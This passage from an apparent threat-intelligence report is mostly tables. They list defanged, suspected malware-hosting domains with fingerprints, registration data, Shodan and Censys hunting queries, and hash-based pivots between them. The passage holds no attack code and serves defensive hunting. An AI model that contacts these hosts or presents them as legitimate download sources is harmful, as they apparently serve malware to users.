| powershell[.]lat | status words | server transfer prohibited, client hold, client transfer prohibited | rdap 2026-12-17 |
| powershell[.]lat | name servers | moura[.]ns[.]cloudflare[.]com, raquel[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| powershell[.]lat | JARM | not collected (needs a connection to the host) | - |
| ps-ps[.]cc | address and country | 109[.]238[.]86[.]133 GB | urlscan 2026-11-05 |
| ps-ps[.]cc | AS number and name | AS201738 UFO-TECHNOLOGIES-LIMITED UFO TECHNOLOGIES LIMITED, GB | urlscan 2026-11-05 |
| ps-ps[.]cc | server header | nginx/1.18.0 (Ubuntu) | urlscan 2026-11-05 |
| ps-ps[.]cc | page title | not available | urlscan 2026-11-05 |
| ps-ps[.]cc | HTTP status | 200 | urlscan 2026-11-05 |
| ps-ps[.]cc | PTR | not available | urlscan 2026-11-05 |
| ps-ps[.]cc | TLS issuer and valid from | YR2 2026-10-31 | urlscan 2026-11-05 |
| ps-ps[.]cc | certificate hash | not available from this source | urlscan 2026-11-05 |
| ps-ps[.]cc | SHA-256 of the main document | 0d13e956cd34db3481e7998ae91efffb75be7c7288061532358c977599ec1c92 | urlscan 2026-11-05 |
| ps-ps[.]cc | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-05 |
| ps-ps[.]cc | registration day and registrar | 2026-09-28 NICENIC INTERNATIONAL GROUP CO., LIMITED | rdap 2026-12-17 |
| ps-ps[.]cc | status words | client delete prohibited, client transfer prohibited | rdap 2026-12-17 |
| ps-ps[.]cc | name servers | coral[.]spicas[.]top, harbor[.]spicas[.]top | rdap 2026-12-17 |
| ps-ps[.]cc | JARM | not collected (needs a connection to the host) | - |
| quickrun31[.]cc | address and country | 172[.]67[.]205[.]247 not available | urlscan 2026-11-22 |
| quickrun31[.]cc | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-22 |
| quickrun31[.]cc | server header | cloudflare | urlscan 2026-11-22 |
| quickrun31[.]cc | page title | not available | urlscan 2026-11-22 |
| quickrun31[.]cc | HTTP status | 200 | urlscan 2026-11-22 |
| quickrun31[.]cc | PTR | not available | urlscan 2026-11-22 |
| quickrun31[.]cc | TLS issuer and valid from | YE1 2026-11-10 | urlscan 2026-11-22 |
| quickrun31[.]cc | certificate hash | not available from this source | urlscan 2026-11-22 |
| quickrun31[.]cc | SHA-256 of the main document | 109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 | urlscan 2026-11-22 |
| quickrun31[.]cc | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-22 |
| quickrun31[.]cc | registration day and registrar | 2026-11-10 Dynadot Inc | rdap 2026-12-17 |
| quickrun31[.]cc | status words | client hold, client transfer prohibited | rdap 2026-12-17 |
| quickrun31[.]cc | name servers | not available | rdap 2026-12-17 |
| quickrun31[.]cc | JARM | not collected (needs a connection to the host) | - |
| scheduler[.]echoform32[.]club | public scan | no public scan | urlscan |
| scheduler[.]echoform32[.]club | registration | registration: not shown | - |
| scheduler[.]echoform32[.]club | JARM | not collected (needs a connection to the host) | - |
| toolget2[.]lol | address and country | 188[.]114[.]96[.]3 not available | urlscan 2026-11-12 |
| toolget2[.]lol | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-12 |
| toolget2[.]lol | server header | cloudflare | urlscan 2026-11-12 |
| toolget2[.]lol | page title | Suspected Malware &#124; Cloudflare | urlscan 2026-11-12 |
| toolget2[.]lol | HTTP status | 403 | urlscan 2026-11-12 |
| toolget2[.]lol | PTR | not available | urlscan 2026-11-12 |
| toolget2[.]lol | TLS issuer and valid from | YE2 2026-11-02 | urlscan 2026-11-12 |
| toolget2[.]lol | certificate hash | not available from this source | urlscan 2026-11-12 |
| toolget2[.]lol | SHA-256 of the main document | fadf63030c899cef4baf572db48efb109f1b3bcf3165e41f1ebd97292ddbd819 | urlscan 2026-11-12 |
| toolget2[.]lol | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-12 |
| toolget2[.]lol | registration day and registrar | 2026-11-02 Dynadot Inc | rdap 2026-12-17 |
| toolget2[.]lol | status words | server transfer prohibited, client transfer prohibited | rdap 2026-12-17 |
| toolget2[.]lol | name servers | adaline[.]ns[.]cloudflare[.]com, drake[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| toolget2[.]lol | JARM | not collected (needs a connection to the host) | - |
| windows-defender[.]cc | address and country | 109[.]238[.]86[.]133 GB | urlscan 2026-11-10 |
| windows-defender[.]cc | AS number and name | AS201738 UFO-TECHNOLOGIES-LIMITED UFO TECHNOLOGIES LIMITED, GB | urlscan 2026-11-10 |
| windows-defender[.]cc | server header | Apache/2.4.52 (Ubuntu) | urlscan 2026-11-10 |
| windows-defender[.]cc | page title | not available | urlscan 2026-11-10 |
| windows-defender[.]cc | HTTP status | 200 | urlscan 2026-11-10 |
| windows-defender[.]cc | PTR | not available | urlscan 2026-11-10 |
| windows-defender[.]cc | TLS issuer and valid from | YR1 2026-11-04 | urlscan 2026-11-10 |
| windows-defender[.]cc | certificate hash | not available from this source | urlscan 2026-11-10 |
| windows-defender[.]cc | SHA-256 of the main document | e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 | urlscan 2026-11-10 |
| windows-defender[.]cc | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-10 |
| windows-defender[.]cc | registration day and registrar | 2026-11-04 NICENIC INTERNATIONAL GROUP CO., LIMITED | rdap 2026-12-17 |
| windows-defender[.]cc | status words | client delete prohibited, client transfer prohibited | rdap 2026-12-17 |
| windows-defender[.]cc | name servers | coral[.]spicas[.]top, harbor[.]spicas[.]top | rdap 2026-12-17 |
| windows-defender[.]cc | JARM | not collected (needs a connection to the host) | - |

Ready strings for other services (not run here):

| host | fingerprint | service | query |
| --- | --- | --- | --- |
| appget29[.]tools | address and country | Shodan | no documented query |
| appget29[.]tools | address and country | Censys | no documented query |
| appget29[.]tools | AS number and name | Shodan | no documented query |
| appget29[.]tools | AS number and name | Censys | no documented query |
| appget29[.]tools | server header | Shodan | no documented query |
| appget29[.]tools | server header | Censys | no documented query |
| appget29[.]tools | page title | Shodan | not available |
| appget29[.]tools | page title | Censys | not available |
| appget29[.]tools | HTTP status | Shodan | http.status:200 |
| appget29[.]tools | HTTP status | Censys | no documented query |
| appget29[.]tools | PTR | Shodan | no documented query |
| appget29[.]tools | PTR | Censys | no documented query |
| appget29[.]tools | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| appget29[.]tools | TLS issuer and valid from | Censys | no documented query |
| appget29[.]tools | certificate hash | Shodan | not available from this source |
| appget29[.]tools | certificate hash | Censys | not available from this source |
| appget29[.]tools | SHA-256 of the main document | Shodan | not available from this source |
| appget29[.]tools | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 |
| appget29[.]tools | favicon SHA-256 and Shodan form | Shodan | not available |
| appget29[.]tools | favicon SHA-256 and Shodan form | Censys | not available |
| appget29[.]tools | registration and name servers | Shodan | no documented query |
| appget29[.]tools | registration and name servers | Censys | no documented query |
| appget29[.]tools | JARM | Shodan | not collected (needs a connection to the host) |
| appget29[.]tools | JARM | Censys | not collected (needs a connection to the host) |
| bloodcheats[.]biz | address and country | Shodan | no documented query |
| bloodcheats[.]biz | address and country | Censys | no documented query |
| bloodcheats[.]biz | AS number and name | Shodan | no documented query |
| bloodcheats[.]biz | AS number and name | Censys | no documented query |
| bloodcheats[.]biz | server header | Shodan | no documented query |
| bloodcheats[.]biz | server header | Censys | no documented query |
| bloodcheats[.]biz | page title | Shodan | no query (text cut, escaped or with a host name) |
| bloodcheats[.]biz | page title | Censys | no query (text cut, escaped or with a host name) |
| bloodcheats[.]biz | HTTP status | Shodan | http.status:200 |
| bloodcheats[.]biz | HTTP status | Censys | no documented query |
| bloodcheats[.]biz | PTR | Shodan | no documented query |
| bloodcheats[.]biz | PTR | Censys | no documented query |
| bloodcheats[.]biz | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| bloodcheats[.]biz | TLS issuer and valid from | Censys | no documented query |
| bloodcheats[.]biz | certificate hash | Shodan | not available from this source |
| bloodcheats[.]biz | certificate hash | Censys | not available from this source |
| bloodcheats[.]biz | SHA-256 of the main document | Shodan | not available from this source |
| bloodcheats[.]biz | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:cbf20d1e9d5a3314f26996f2033184c7b48c73487c353f26eda5ff6bfefccbd1 |
| bloodcheats[.]biz | favicon SHA-256 and Shodan form | Shodan | not available |
| bloodcheats[.]biz | favicon SHA-256 and Shodan form | Censys | not available |
| bloodcheats[.]biz | registration and name servers | Shodan | no documented query |
| bloodcheats[.]biz | registration and name servers | Censys | no documented query |
| bloodcheats[.]biz | JARM | Shodan | not collected (needs a connection to the host) |
| bloodcheats[.]biz | JARM | Censys | not collected (needs a connection to the host) |
| fastpkg64[.]cc | address and country | Shodan | no documented query |
| fastpkg64[.]cc | address and country | Censys | no documented query |
| fastpkg64[.]cc | AS number and name | Shodan | no documented query |
| fastpkg64[.]cc | AS number and name | Censys | no documented query |
| fastpkg64[.]cc | server header | Shodan | no documented query |
| fastpkg64[.]cc | server header | Censys | no documented query |
| fastpkg64[.]cc | page title | Shodan | not available |
| fastpkg64[.]cc | page title | Censys | not available |
| fastpkg64[.]cc | HTTP status | Shodan | http.status:200 |
| fastpkg64[.]cc | HTTP status | Censys | no documented query |
| fastpkg64[.]cc | PTR | Shodan | no documented query |
| fastpkg64[.]cc | PTR | Censys | no documented query |
| fastpkg64[.]cc | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| fastpkg64[.]cc | TLS issuer and valid from | Censys | no documented query |
| fastpkg64[.]cc | certificate hash | Shodan | not available from this source |
| fastpkg64[.]cc | certificate hash | Censys | not available from this source |
| fastpkg64[.]cc | SHA-256 of the main document | Shodan | not available from this source |
| fastpkg64[.]cc | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 |
| fastpkg64[.]cc | favicon SHA-256 and Shodan form | Shodan | not available |
| fastpkg64[.]cc | favicon SHA-256 and Shodan form | Censys | not available |
| fastpkg64[.]cc | registration and name servers | Shodan | no documented query |
| fastpkg64[.]cc | registration and name servers | Censys | no documented query |
| fastpkg64[.]cc | JARM | Shodan | not collected (needs a connection to the host) |
| fastpkg64[.]cc | JARM | Censys | not collected (needs a connection to the host) |
| git-software[.]cc | address and country | Shodan | no documented query |
| git-software[.]cc | address and country | Censys | no documented query |
| git-software[.]cc | AS number and name | Shodan | no documented query |
| git-software[.]cc | AS number and name | Censys | no documented query |
| git-software[.]cc | server header | Shodan | no documented query |
| git-software[.]cc | server header | Censys | no documented query |
| git-software[.]cc | page title | Shodan | http.title:&#34;403 Forbidden&#34; |
| git-software[.]cc | page title | Censys | host.services.endpoints.http.html_title:&#34;403 Forbidden&#34; |
| git-software[.]cc | HTTP status | Shodan | http.status:403 |
| git-software[.]cc | HTTP status | Censys | no documented query |
| git-software[.]cc | PTR | Shodan | no documented query |
| git-software[.]cc | PTR | Censys | no documented query |
| git-software[.]cc | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YR1&#34; |
| git-software[.]cc | TLS issuer and valid from | Censys | no documented query |
| git-software[.]cc | certificate hash | Shodan | not available from this source |
| git-software[.]cc | certificate hash | Censys | not available from this source |
| git-software[.]cc | SHA-256 of the main document | Shodan | not available from this source |
| git-software[.]cc | SHA-256 of the main document | Censys | not usable (error page) |
| git-software[.]cc | favicon SHA-256 and Shodan form | Shodan | not available |
| git-software[.]cc | favicon SHA-256 and Shodan form | Censys | not available |
| git-software[.]cc | registration and name servers | Shodan | no documented query |
| git-software[.]cc | registration and name servers | Censys | no documented query |
| git-software[.]cc | JARM | Shodan | not collected (needs a connection to the host) |
| git-software[.]cc | JARM | Censys | not collected (needs a connection to the host) |
| monolit[.]sbs | address and country | Shodan | no documented query |
| monolit[.]sbs | address and country | Censys | no documented query |
| monolit[.]sbs | AS number and name | Shodan | no documented query |
| monolit[.]sbs | AS number and name | Censys | no documented query |
| monolit[.]sbs | server header | Shodan | no documented query |
| monolit[.]sbs | server header | Censys | no documented query |
| monolit[.]sbs | page title | Shodan | http.title:&#34;403 Forbidden&#34; |
| monolit[.]sbs | page title | Censys | host.services.endpoints.http.html_title:&#34;403 Forbidden&#34; |
| monolit[.]sbs | HTTP status | Shodan | http.status:403 |
| monolit[.]sbs | HTTP status | Censys | no documented query |
| monolit[.]sbs | PTR | Shodan | no documented query |
| monolit[.]sbs | PTR | Censys | no documented query |
| monolit[.]sbs | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| monolit[.]sbs | TLS issuer and valid from | Censys | no documented query |
| monolit[.]sbs | certificate hash | Shodan | not available from this source |
| monolit[.]sbs | certificate hash | Censys | not available from this source |
| monolit[.]sbs | SHA-256 of the main document | Shodan | not available from this source |
| monolit[.]sbs | SHA-256 of the main document | Censys | not usable (error page) |
| monolit[.]sbs | favicon SHA-256 and Shodan form | Shodan | not available |
| monolit[.]sbs | favicon SHA-256 and Shodan form | Censys | not available |
| monolit[.]sbs | registration and name servers | Shodan | no documented query |
| monolit[.]sbs | registration and name servers | Censys | no documented query |
| monolit[.]sbs | JARM | Shodan | not collected (needs a connection to the host) |
| monolit[.]sbs | JARM | Censys | not collected (needs a connection to the host) |
| pkgload2[.]tools | address and country | Shodan | no documented query |
| pkgload2[.]tools | address and country | Censys | no documented query |
| pkgload2[.]tools | AS number and name | Shodan | no documented query |
| pkgload2[.]tools | AS number and name | Censys | no documented query |
| pkgload2[.]tools | server header | Shodan | no documented query |
| pkgload2[.]tools | server header | Censys | no documented query |
| pkgload2[.]tools | page title | Shodan | not available |
| pkgload2[.]tools | page title | Censys | not available |
| pkgload2[.]tools | HTTP status | Shodan | http.status:200 |
| pkgload2[.]tools | HTTP status | Censys | no documented query |
| pkgload2[.]tools | PTR | Shodan | no documented query |
| pkgload2[.]tools | PTR | Censys | no documented query |
| pkgload2[.]tools | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| pkgload2[.]tools | TLS issuer and valid from | Censys | no documented query |
| pkgload2[.]tools | certificate hash | Shodan | not available from this source |
| pkgload2[.]tools | certificate hash | Censys | not available from this source |
| pkgload2[.]tools | SHA-256 of the main document | Shodan | not available from this source |
| pkgload2[.]tools | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 |
| pkgload2[.]tools | favicon SHA-256 and Shodan form | Shodan | not available |
| pkgload2[.]tools | favicon SHA-256 and Shodan form | Censys | not available |
| pkgload2[.]tools | registration and name servers | Shodan | no documented query |
| pkgload2[.]tools | registration and name servers | Censys | no documented query |
| pkgload2[.]tools | JARM | Shodan | not collected (needs a connection to the host) |
| pkgload2[.]tools | JARM | Censys | not collected (needs a connection to the host) |
| pkgsetup[.]cc | address and country | Shodan | no documented query |
| pkgsetup[.]cc | address and country | Censys | no documented query |
| pkgsetup[.]cc | AS number and name | Shodan | no documented query |
| pkgsetup[.]cc | AS number and name | Censys | no documented query |
| pkgsetup[.]cc | server header | Shodan | no documented query |
| pkgsetup[.]cc | server header | Censys | no documented query |
| pkgsetup[.]cc | page title | Shodan | not available |
| pkgsetup[.]cc | page title | Censys | not available |
| pkgsetup[.]cc | HTTP status | Shodan | http.status:200 |
| pkgsetup[.]cc | HTTP status | Censys | no documented query |
| pkgsetup[.]cc | PTR | Shodan | no documented query |
| pkgsetup[.]cc | PTR | Censys | no documented query |
| pkgsetup[.]cc | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| pkgsetup[.]cc | TLS issuer and valid from | Censys | no documented query |
| pkgsetup[.]cc | certificate hash | Shodan | not available from this source |
| pkgsetup[.]cc | certificate hash | Censys | not available from this source |
| pkgsetup[.]cc | SHA-256 of the main document | Shodan | not available from this source |
| pkgsetup[.]cc | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:efe95331de71c74f2f415973bba2dbe11e13b82758de9ae49b89e69da6ede61a |
| pkgsetup[.]cc | favicon SHA-256 and Shodan form | Shodan | not available |
| pkgsetup[.]cc | favicon SHA-256 and Shodan form | Censys | not available |
| pkgsetup[.]cc | registration and name servers | Shodan | no documented query |
| pkgsetup[.]cc | registration and name servers | Censys | no documented query |
| pkgsetup[.]cc | JARM | Shodan | not collected (needs a connection to the host) |
| pkgsetup[.]cc | JARM | Censys | not collected (needs a connection to the host) |
| power-shell[.]cc | address and country | Shodan | no documented query |
| power-shell[.]cc | address and country | Censys | no documented query |
| power-shell[.]cc | AS number and name | Shodan | no documented query |
| power-shell[.]cc | AS number and name | Censys | no documented query |
| power-shell[.]cc | server header | Shodan | no documented query |
| power-shell[.]cc | server header | Censys | no documented query |
| power-shell[.]cc | page title | Shodan | not available |
| power-shell[.]cc | page title | Censys | not available |
| power-shell[.]cc | HTTP status | Shodan | not available |
| power-shell[.]cc | HTTP status | Censys | no documented query |
| power-shell[.]cc | PTR | Shodan | no documented query |
| power-shell[.]cc | PTR | Censys | no documented query |
| power-shell[.]cc | TLS issuer and valid from | Shodan | not available |
| power-shell[.]cc | TLS issuer and valid from | Censys | no documented query |
| power-shell[.]cc | certificate hash | Shodan | not available from this source |
| power-shell[.]cc | certificate hash | Censys | not available from this source |
| power-shell[.]cc | SHA-256 of the main document | Shodan | not available |
| power-shell[.]cc | SHA-256 of the main document | Censys | not available |
| power-shell[.]cc | favicon SHA-256 and Shodan form | Shodan | not available |
| power-shell[.]cc | favicon SHA-256 and Shodan form | Censys | not available |
| power-shell[.]cc | registration and name servers | Shodan | no documented query |
| power-shell[.]cc | registration and name servers | Censys | no documented query |
| power-shell[.]cc | JARM | Shodan | not collected (needs a connection to the host) |
| power-shell[.]cc | JARM | Censys | not collected (needs a connection to the host) |
| powershell[.]lat | address and country | Shodan | no documented query |
| powershell[.]lat | address and country | Censys | no documented query |
| powershell[.]lat | AS number and name | Shodan | no documented query |
| powershell[.]lat | AS number and name | Censys | no documented query |
| powershell[.]lat | server header | Shodan | no documented query |
| powershell[.]lat | server header | Censys | no documented query |
| powershell[.]lat | page title | Shodan | http.title:&#34;403 Forbidden&#34; |
| powershell[.]lat | page title | Censys | host.services.endpoints.http.html_title:&#34;403 Forbidden&#34; |
| powershell[.]lat | HTTP status | Shodan | http.status:403 |
| powershell[.]lat | HTTP status | Censys | no documented query |
| powershell[.]lat | PTR | Shodan | no documented query |
| powershell[.]lat | PTR | Censys | no documented query |
| powershell[.]lat | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| powershell[.]lat | TLS issuer and valid from | Censys | no documented query |
| powershell[.]lat | certificate hash | Shodan | not available from this source |
| powershell[.]lat | certificate hash | Censys | not available from this source |
| powershell[.]lat | SHA-256 of the main document | Shodan | not available from this source |
| powershell[.]lat | SHA-256 of the main document | Censys | not usable (error page) |
| powershell[.]lat | favicon SHA-256 and Shodan form | Shodan | not available |
| powershell[.]lat | favicon SHA-256 and Shodan form | Censys | not available |
| powershell[.]lat | registration and name servers | Shodan | no documented query |
| powershell[.]lat | registration and name servers | Censys | no documented query |
| powershell[.]lat | JARM | Shodan | not collected (needs a connection to the host) |
| powershell[.]lat | JARM | Censys | not collected (needs a connection to the host) |
| ps-ps[.]cc | address and country | Shodan | no documented query |
| ps-ps[.]cc | address and country | Censys | no documented query |
| ps-ps[.]cc | AS number and name | Shodan | no documented query |
| ps-ps[.]cc | AS number and name | Censys | no documented query |
| ps-ps[.]cc | server header | Shodan | no documented query |
| ps-ps[.]cc | server header | Censys | no documented query |
| ps-ps[.]cc | page title | Shodan | not available |
| ps-ps[.]cc | page title | Censys | not available |
| ps-ps[.]cc | HTTP status | Shodan | http.status:200 |
| ps-ps[.]cc | HTTP status | Censys | no documented query |
| ps-ps[.]cc | PTR | Shodan | no documented query |
| ps-ps[.]cc | PTR | Censys | no documented query |
| ps-ps[.]cc | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YR2&#34; |
| ps-ps[.]cc | TLS issuer and valid from | Censys | no documented query |
| ps-ps[.]cc | certificate hash | Shodan | not available from this source |
| ps-ps[.]cc | certificate hash | Censys | not available from this source |
| ps-ps[.]cc | SHA-256 of the main document | Shodan | not available from this source |
| ps-ps[.]cc | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:0d13e956cd34db3481e7998ae91efffb75be7c7288061532358c977599ec1c92 |
| ps-ps[.]cc | favicon SHA-256 and Shodan form | Shodan | not available |
| ps-ps[.]cc | favicon SHA-256 and Shodan form | Censys | not available |
| ps-ps[.]cc | registration and name servers | Shodan | no documented query |
| ps-ps[.]cc | registration and name servers | Censys | no documented query |
| ps-ps[.]cc | JARM | Shodan | not collected (needs a connection to the host) |
| ps-ps[.]cc | JARM | Censys | not collected (needs a connection to the host) |
| quickrun31[.]cc | address and country | Shodan | no documented query |
| quickrun31[.]cc | address and country | Censys | no documented query |
| quickrun31[.]cc | AS number and name | Shodan | no documented query |
| quickrun31[.]cc | AS number and name | Censys | no documented query |
| quickrun31[.]cc | server header | Shodan | no documented query |
| quickrun31[.]cc | server header | Censys | no documented query |
| quickrun31[.]cc | page title | Shodan | not available |
| quickrun31[.]cc | page title | Censys | not available |
| quickrun31[.]cc | HTTP status | Shodan | http.status:200 |
| quickrun31[.]cc | HTTP status | Censys | no documented query |
| quickrun31[.]cc | PTR | Shodan | no documented query |
| quickrun31[.]cc | PTR | Censys | no documented query |
| quickrun31[.]cc | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| quickrun31[.]cc | TLS issuer and valid from | Censys | no documented query |
| quickrun31[.]cc | certificate hash | Shodan | not available from this source |
| quickrun31[.]cc | certificate hash | Censys | not available from this source |
| quickrun31[.]cc | SHA-256 of the main document | Shodan | not available from this source |
| quickrun31[.]cc | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 |
| quickrun31[.]cc | favicon SHA-256 and Shodan form | Shodan | not available |
| quickrun31[.]cc | favicon SHA-256 and Shodan form | Censys | not available |
| quickrun31[.]cc | registration and name servers | Shodan | no documented query |
| quickrun31[.]cc | registration and name servers | Censys | no documented query |
| quickrun31[.]cc | JARM | Shodan | not collected (needs a connection to the host) |
| quickrun31[.]cc | JARM | Censys | not collected (needs a connection to the host) |
| toolget2[.]lol | address and country | Shodan | no documented query |
| toolget2[.]lol | address and country | Censys | no documented query |
| toolget2[.]lol | AS number and name | Shodan | no documented query |
| toolget2[.]lol | AS number and name | Censys | no documented query |
| toolget2[.]lol | server header | Shodan | no documented query |
| toolget2[.]lol | server header | Censys | no documented query |
| toolget2[.]lol | page title | Shodan | http.title:&#34;Suspected Malware &#124; Cloudflare&#34; |
| toolget2[.]lol | page title | Censys | host.services.endpoints.http.html_title:&#34;Suspected Malware &#124; Cloudflare&#34; |
| toolget2[.]lol | HTTP status | Shodan | http.status:403 |
| toolget2[.]lol | HTTP status | Censys | no documented query |
| toolget2[.]lol | PTR | Shodan | no documented query |
| toolget2[.]lol | PTR | Censys | no documented query |
| toolget2[.]lol | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| toolget2[.]lol | TLS issuer and valid from | Censys | no documented query |
| toolget2[.]lol | certificate hash | Shodan | not available from this source |
| toolget2[.]lol | certificate hash | Censys | not available from this source |
| toolget2[.]lol | SHA-256 of the main document | Shodan | not available from this source |
| toolget2[.]lol | SHA-256 of the main document | Censys | not usable (error page) |
| toolget2[.]lol | favicon SHA-256 and Shodan form | Shodan | not available |
| toolget2[.]lol | favicon SHA-256 and Shodan form | Censys | not available |
| toolget2[.]lol | registration and name servers | Shodan | no documented query |
| toolget2[.]lol | registration and name servers | Censys | no documented query |
| toolget2[.]lol | JARM | Shodan | not collected (needs a connection to the host) |
| toolget2[.]lol | JARM | Censys | not collected (needs a connection to the host) |
| windows-defender[.]cc | address and country | Shodan | no documented query |
| windows-defender[.]cc | address and country | Censys | no documented query |
| windows-defender[.]cc | AS number and name | Shodan | no documented query |
| windows-defender[.]cc | AS number and name | Censys | no documented query |
| windows-defender[.]cc | server header | Shodan | no documented query |
| windows-defender[.]cc | server header | Censys | no documented query |
| windows-defender[.]cc | page title | Shodan | not available |
| windows-defender[.]cc | page title | Censys | not available |
| windows-defender[.]cc | HTTP status | Shodan | http.status:200 |
| windows-defender[.]cc | HTTP status | Censys | no documented query |
| windows-defender[.]cc | PTR | Shodan | no documented query |
| windows-defender[.]cc | PTR | Censys | no documented query |
| windows-defender[.]cc | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YR1&#34; |
| windows-defender[.]cc | TLS issuer and valid from | Censys | no documented query |
| windows-defender[.]cc | certificate hash | Shodan | not available from this source |
| windows-defender[.]cc | certificate hash | Censys | not available from this source |
| windows-defender[.]cc | SHA-256 of the main document | Shodan | not available from this source |
| windows-defender[.]cc | SHA-256 of the main document | Censys | not usable (empty body) |
| windows-defender[.]cc | favicon SHA-256 and Shodan form | Shodan | not available |
| windows-defender[.]cc | favicon SHA-256 and Shodan form | Censys | not available |
| windows-defender[.]cc | registration and name servers | Shodan | no documented query |
| windows-defender[.]cc | registration and name servers | Censys | no documented query |
| windows-defender[.]cc | JARM | Shodan | not collected (needs a connection to the host) |
| windows-defender[.]cc | JARM | Censys | not collected (needs a connection to the host) |

### Pivots

| query | kind | run day | public hosts in the results | scans of them | first scan | last scan |
| --- | --- | --- | --- | --- | --- | --- |
| hash:109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 | document hash | 2026-12-17 | 192[.]162[.]199[.]246, 192[.]162[.]199[.]249, appget29[.]tools, appkit69[.]lol, fastpkg64[.]cc, pkgload2[.]tools, quickrun31[.]cc | 19 | 2026-09-11 | 2026-12-10 |
| page.ip: (for appget29[.]tools) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:appget29[.]tools | sibling name (weak) | 2026-12-17 | appget29[.]tools | 3 | 2026-11-25 | 2026-12-04 |
| hash:cbf20d1e9d5a3314f26996f2033184c7b48c73487c353f26eda5ff6bfefccbd1 | document hash | 2026-12-17 | bloodcheats[.]biz | 3 | 2026-11-25 | 2026-12-14 |
| page.ip:"45[.]128[.]234[.]8" | shared address (weak) | 2026-12-17 | bloodcheats[.]biz | 4 | 2026-11-25 | 2026-12-14 |
| page.apexDomain:bloodcheats[.]biz | sibling name (weak) | 2026-12-17 | bloodcheats[.]biz | 4 | 2026-11-25 | 2026-12-14 |
| page.apexDomain:devtools8[.]lol | sibling name (weak) | 2026-12-17 | none | 0 | - | - |
| page.ip: (for fastpkg64[.]cc) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:fastpkg64[.]cc | sibling name (weak) | 2026-12-17 | fastpkg64[.]cc | 14 | 2026-11-30 | 2026-12-12 |
| hash: (for git-software[.]cc) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip:"109[.]238[.]86[.]133" | shared address (weak) | 2026-12-17 | broad: not used as a pivot | - | - | - |
| page.apexDomain:git-software[.]cc | sibling name (weak) | 2026-12-17 | git-software[.]cc | 5 | 2026-11-01 | 2026-11-05 |
| page.apexDomain: (for log[.]travelvault[.]today) | sibling name (weak) | 2026-12-17 | not run: registration not shown | - | - | - |
| page.apexDomain: (for meta3[.]grovestack[.]one) | sibling name (weak) | 2026-12-17 | not run: registration not shown | - | - | - |
| hash: (for monolit[.]sbs) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip: (for monolit[.]sbs) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:monolit[.]sbs | sibling name (weak) | 2026-12-17 | monolit[.]sbs | 12 | 2026-11-18 | 2026-12-02 |
| page.ip: (for pkgload2[.]tools) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:pkgload2[.]tools | sibling name (weak) | 2026-12-17 | pkgload2[.]tools | 2 | 2026-11-29 | 2026-11-29 |
| hash:efe95331de71c74f2f415973bba2dbe11e13b82758de9ae49b89e69da6ede61a | document hash | 2026-12-17 | pkgsetup[.]cc | 1 | 2026-11-25 | 2026-11-25 |
| page.ip: (for pkgsetup[.]cc) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:pkgsetup[.]cc | sibling name (weak) | 2026-12-17 | pkgsetup[.]cc | 5 | 2026-11-25 | 2026-12-06 |
| page.ip: (for power-shell[.]cc) | shared address (weak) | 2026-12-17 | not run: no address in the scan | - | - | - |
| page.apexDomain:power-shell[.]cc | sibling name (weak) | 2026-12-17 | power-shell[.]cc | 16 | 2026-10-19 | 2026-11-19 |
| hash: (for powershell[.]lat) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip: (for powershell[.]lat) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:powershell[.]lat | sibling name (weak) | 2026-12-17 | powershell[.]lat | 3 | 2026-11-10 | 2026-11-10 |
| hash:0d13e956cd34db3481e7998ae91efffb75be7c7288061532358c977599ec1c92 | document hash | 2026-12-17 | ps-ps[.]cc | 1 | 2026-11-05 | 2026-11-05 |
